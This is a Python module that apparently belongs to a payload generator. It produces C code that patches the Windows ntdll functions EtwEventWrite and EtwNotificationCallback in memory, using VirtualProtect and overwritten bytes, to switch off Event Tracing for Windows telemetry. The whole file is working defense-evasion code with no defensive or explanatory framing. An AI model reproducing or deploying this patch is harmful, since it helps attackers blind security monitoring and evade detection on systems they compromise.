class _etw_bypass:
    def __init__(self):
        self.name = "etw-bypass"
        self.desc = "ETW Bypass patches EtwEventWrite and disables ETW tracing"

    def gen_header(self):
        return "int _patch_etw(void);\nvoid _cleanup_etw(void);"

    def gen_helpers(self):
        return """
static void* _get_ntdll_module(void) {
    void* h = GetModuleHandleA("ntdll.dll");
    if (!h) {
        h = LoadLibraryA("ntdll.dll");
        if (!h) return 0;
    }
    return h;
}

static int _patch_function(void* target, unsigned char* patch, unsigned int patch_size) {
    if (!target) return 0;
    DWORD old;
    if (!VirtualProtect(target, patch_size, PAGE_EXECUTE_READWRITE, &old)) return 0;
    memcpy(target, patch, patch_size);
    VirtualProtect(target, patch_size, old, &old);
    return 1;
}
"""

    def gen_code(self, hash_target=None):
        return """
int _patch_etw(void) {
    void* ntdll = _get_ntdll_module();
    if (!ntdll) return 0;

    void* etw_event_write = GetProcAddress((HMODULE)ntdll, "EtwEventWrite");
    if (!etw_event_write) return 0;

    unsigned char patch_ret[] = { 0xC2, 0x14, 0x00 };

    if (!_patch_function(etw_event_write, patch_ret, sizeof(patch_ret))) {
        return 0;
    }

    void* etw_notification = GetProcAddress((HMODULE)ntdll, "EtwNotificationCallback");
    if (etw_notification) {
        unsigned char patch_nop[] = { 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0xC3 };
        _patch_function(etw_notification, patch_nop, sizeof(patch_nop));
    }

    return 1;
}

void _cleanup_etw(void) {
}
"""
